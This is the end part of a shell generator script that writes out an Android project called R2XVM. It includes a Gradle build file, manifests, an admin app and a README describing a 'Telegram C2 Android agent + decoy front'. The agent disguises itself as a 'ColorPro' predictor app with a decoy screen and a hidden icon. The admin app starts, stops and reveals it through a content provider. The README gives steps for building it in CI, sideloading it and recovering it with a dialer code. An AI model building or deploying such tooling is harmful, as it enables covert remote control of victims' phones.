                storePassword = project.findProperty("ksPass") as String
                keyAlias = project.findProperty("ksAlias") as String
                keyPassword = project.findProperty("ksKeyPass") as String
            }
        }
    }

    buildTypes {
        release {
            isMinifyEnabled = true
            isShrinkResources = true
            proguardFiles(getDefaultProguardFile("proguard-android-optimize.txt"), "proguard-rules.pro")
            if (ksFile != null) signingConfig = signingConfigs.getByName("rel")
        }
    }

    buildFeatures { viewBinding = true }

    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
    lint { abortOnError = false }
}

dependencies {
    implementation("androidx.core:core-ktx:1.12.0")
    implementation("androidx.appcompat:appcompat:1.6.1")
}
R2X
say admin/build.gradle.kts

cat > admin/proguard-rules.pro <<'R2X'
-repackageclasses
R2X
say admin/proguard-rules.pro

cat > admin/src/main/AndroidManifest.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">

    <uses-permission android:name="com.r2xvm.agent.ADMIN_ACCESS" />

    <queries>
        <package android:name="com.predictor.colorpro" />
    </queries>

    <application
        android:allowBackup="false"
        android:label="ColorPro Admin"
        android:theme="@style/Theme.AppCompat.NoActionBar">

        <activity
            android:name=".AdminActivity"
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
R2X
say admin manifest

cat > admin/src/main/res/layout/activity_admin.xml <<'R2X'
<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:layout_width="match_parent"
    android:layout_height="match_parent"
    android:orientation="vertical"
    android:padding="20dp"
    android:background="#0B0E14">

    <TextView
        android:layout_width="wrap_content"
        android:layout_height="wrap_content"
        android:text="ColorPro Admin"
        android:textColor="#E6EDF3"
        android:textSize="20sp"
        android:textStyle="bold" />

    <TextView
        android:id="@+id/status"
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:layout_marginTop="10dp"
        android:text="checking..."
        android:textColor="#8B949E" />

    <Button
        android:id="@+id/show"
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:layout_marginTop="20dp"
        android:text="Icon wapas lao" />

    <Button
        android:id="@+id/start"
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:text="Agent start" />

    <Button
        android:id="@+id/stop"
        android:layout_width="match_parent"
        android:layout_height="wrap_content"
        android:text="Agent stop" />
</LinearLayout>
R2X
say admin layout

cat > admin/src/main/java/com/r2xvm/admin/AdminActivity.kt <<'R2X'
package com.r2xvm.admin

import android.content.ComponentName
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import com.r2xvm.admin.databinding.ActivityAdminBinding

class AdminActivity : AppCompatActivity() {

    private lateinit var b: ActivityAdminBinding
    private val uri = Uri.parse("content://com.r2xvm.agent.provider")
    private val agentPkg = "com.predictor.colorpro"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        b = ActivityAdminBinding.inflate(layoutInflater)
        setContentView(b.root)

        b.show.setOnClickListener { call("show") }
        b.start.setOnClickListener { call("start") }
        b.stop.setOnClickListener { call("stop") }
        ping()
    }

    private fun ping() {
        runCatching {
            val r = contentResolver.call(uri, "ping", null, Bundle())
            b.status.text = if (r?.getBoolean("alive") == true) {
                "agent reachable · hidden=${r.getBoolean("hidden")}"
            } else {
                "provider se jawab nahi aaya"
            }
        }.onFailure {
            b.status.text = "agent app nahi mili (ya signature mismatch)\n${it.message}"
        }
    }

    private fun call(method: String) {
        runCatching {
            contentResolver.call(uri, method, null, Bundle())
            Toast.makeText(this, "$method ok", Toast.LENGTH_SHORT).show()
            ping()
        }.onFailure {
            Toast.makeText(this, "fail: ${it.message}", Toast.LENGTH_LONG).show()
            openAgent()
        }
    }

    private fun openAgent() {
        runCatching {
            startActivity(
                Intent().setComponent(ComponentName(agentPkg, "$agentPkg.DecoyActivity"))
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            )
        }
    }
}
R2X
say AdminActivity.kt

cat > README.md <<'R2X'
# R2XVM

Telegram C2 Android agent + decoy front. Sideload only, targetSdk 32.

## Build

1. Repo me `gen.sh` aur `.github/workflows/build.yml` rakho.
2. Settings -> Secrets and variables -> Actions -> `BOT_TOKEN` add karo.
3. Actions -> build -> Run workflow.
4. Artifact `apks` download karo.

`gen.sh` har run pe poora source tree likhta hai, phir gradle build hota hai.
Repo me source commit nahi hota - sirf generator.

## Install order

1. `agent-release.apk` install -> onboarding me permissions do.
2. `admin-release.apk` install.
3. Bot pe `/start`.

## Recovery

- Dialer: `*#*#7777#*#*`
- FGS notification tap
- Admin APK

## Note

Keystore CI me throwaway banta hai. Rebuild pe naya key = admin APK ka
signature match nahi karega, dono dobara install karna padega.
R2X
say README.md

echo
echo "done - $(find . -type f -not -path './.git/*' | wc -l) files"
</script>
